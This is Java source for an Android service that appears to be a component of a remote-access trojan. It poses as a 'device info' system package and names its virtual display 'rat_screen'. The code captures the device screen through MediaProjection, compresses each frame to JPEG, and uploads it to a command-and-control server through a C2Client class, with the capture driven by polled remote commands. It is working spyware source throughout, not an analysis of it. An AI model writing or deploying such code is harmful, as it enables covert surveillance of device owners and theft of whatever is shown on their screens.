package com.system.deviceinfo;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Intent;
import android.graphics.Bitmap;
import android.graphics.PixelFormat;
import android.hardware.display.DisplayManager;
import android.hardware.display.VirtualDisplay;
import android.media.Image;
import android.media.ImageReader;
import android.media.projection.MediaProjection;
import android.media.projection.MediaProjectionManager;
import android.os.Build;
import android.os.Handler;
import android.os.HandlerThread;
import android.os.IBinder;
import android.util.Base64;
import android.view.Display;
import android.view.WindowManager;
import org.json.JSONObject;
import java.io.ByteArrayOutputStream;
import java.nio.ByteBuffer;

public class ScreenCaptureService extends Service {

    private static final String CHANNEL_ID = "capture_channel";
    private static MediaProjection sProjection;
    private static VirtualDisplay sVirtualDisplay;
    private static ImageReader sImageReader;
    private static boolean sAuthorized = false;
    private static int sResultCode;
    private static Intent sResultData;
    private static int sWidth, sHeight, sDensity;
    private static HandlerThread sHandlerThread;
    private static Handler sHandler;

    // 截屏完成回调（CommandExec 轮询这个）
    private static String sLastResult = null; // "ok" | "denied" | "error:..." | null
    private static String sLastFile = null;

    @Override
    public IBinder onBind(Intent intent) { return null; }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        if (intent == null) return START_NOT_STICKY;
        String action = intent.getAction();

        if ("START_CAPTURE".equals(action)) {
            sResultCode = intent.getIntExtra("resultCode", 0);
            sResultData = intent.getParcelableExtra("data");
            startForeground();
            initProjection();
        } else if ("DENIED".equals(action)) {
            sLastResult = "denied";
        }
        return START_NOT_STICKY;
    }

    private void startForeground() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel ch = new NotificationChannel(CHANNEL_ID, "截屏",
                    NotificationManager.IMPORTANCE_LOW);
            getSystemService(NotificationManager.class).createNotificationChannel(ch);
        }
        Notification n = new Notification.Builder(this, CHANNEL_ID)
                .setContentTitle("设备信息")
                .setContentText("屏幕捕获中")
                .setSmallIcon(android.R.drawable.ic_menu_camera)
                .build();
        startForeground(2, n);
    }

    private void initProjection() {
        try {
            MediaProjectionManager mpm = (MediaProjectionManager)
                    getSystemService(MEDIA_PROJECTION_SERVICE);
            sProjection = mpm.getMediaProjection(sResultCode, sResultData);
            sAuthorized = true;

            // 注册回调，projection 停止时清理
            sProjection.registerCallback(new MediaProjection.Callback() {
                @Override
                public void onStop() {
                    releaseDisplay();
                }
            }, null);

            // 读取屏幕尺寸
            WindowManager wm = (WindowManager) getSystemService(WINDOW_SERVICE);
            Display display = wm.getDefaultDisplay();
            android.util.DisplayMetrics dm = new android.util.DisplayMetrics();
            display.getRealMetrics(dm);
            sWidth = dm.widthPixels;
            sHeight = dm.heightPixels;
            sDensity = dm.densityDpi;
        } catch (Exception e) {
            sAuthorized = false;
            sLastResult = "error:" + e.getMessage();
        }
    }

    /** 执行一次截屏并上传，返回结果 JSON */
    public static JSONObject captureNow(String c2BaseUrl) {
        JSONObject result = new JSONObject();
        try {
            if (!sAuthorized || sProjection == null) {
                result.put("status", "not_authorized");
                result.put("hint", "需要先弹授权框，用户需点击立即开始");
                return result;
            }
            if (sImageReader != null) {
                // 复用已有 reader
            } else {
                sImageReader = ImageReader.newInstance(sWidth, sHeight, PixelFormat.RGBA_8888, 2);
                if (sHandlerThread == null) {
                    sHandlerThread = new HandlerThread("capture");
                    sHandlerThread.start();
                    sHandler = new Handler(sHandlerThread.getLooper());
                }
                sVirtualDisplay = sProjection.createVirtualDisplay("rat_screen",
                        sWidth, sHeight, sDensity,
                        DisplayManager.VIRTUAL_DISPLAY_FLAG_AUTO_MIRROR,
                        sImageReader.getSurface(), null, sHandler);
                // 等第一帧
                Thread.sleep(300);
            }

            Image image = null;
            // 轮询取一帧
            for (int i = 0; i < 20; i++) {
                image = sImageReader.acquireLatestImage();
                if (image != null) break;
                Thread.sleep(100);
            }
            if (image == null) {
                result.put("status", "error:no_frame");
                return result;
            }

            // Image -> Bitmap
            Image.Plane[] planes = image.getPlanes();
            ByteBuffer buffer = planes[0].getBuffer();
            int pixelStride = planes[0].getPixelStride();
            int rowStride = planes[0].getRowStride();
            int rowPadding = rowStride - pixelStride * sWidth;

            Bitmap bitmap = Bitmap.createBitmap(
                    sWidth + rowPadding / pixelStride, sHeight,
                    Bitmap.Config.ARGB_8888);
            bitmap.copyPixelsFromBuffer(buffer);
            image.close();

            // 裁掉 padding 那部分
            if (rowPadding > 0) {
                Bitmap cropped = Bitmap.createBitmap(bitmap, 0, 0, sWidth, sHeight);
                bitmap.recycle();
                bitmap = cropped;
            }

            // 压缩 JPEG
            ByteArrayOutputStream baos = new ByteArrayOutputStream();
            bitmap.compress(Bitmap.CompressFormat.JPEG, 80, baos);
            byte[] data = baos.toByteArray();

            // 上传
            String filename = "screenshot_" + System.currentTimeMillis() + ".jpg";
            C2Client.uploadFile(c2BaseUrl, filename, data);

            result.put("status", "ok");
            result.put("file", filename);
            result.put("size", data.length);
            result.put("width", sWidth);
            result.put("height", sHeight);

            sLastResult = "ok";
            sLastFile = filename;

            bitmap.recycle();
        } catch (Exception e) {
            try {
                result.put("status", "error:" + e.getMessage());
            } catch (Exception ex) {}
            sLastResult = "error:" + e.getMessage();
        }
        return result;
    }

    public static boolean isAuthorized() {
        return sAuthorized;
    }

    public static String getLastResult() {
        return sLastResult;
    }

    private static void releaseDisplay() {
        try {
            if (sVirtualDisplay != null) { sVirtualDisplay.release(); sVirtualDisplay = null; }
        } catch (Exception e) {}
        try {
            if (sImageReader != null) { sImageReader.close(); sImageReader = null; }
        } catch (Exception e) {}
        sAuthorized = false;
    }

    @Override
    public void onDestroy() {
        releaseDisplay();
        try { if (sProjection != null) sProjection.stop(); } catch (Exception e) {}
        super.onDestroy();
    }
}
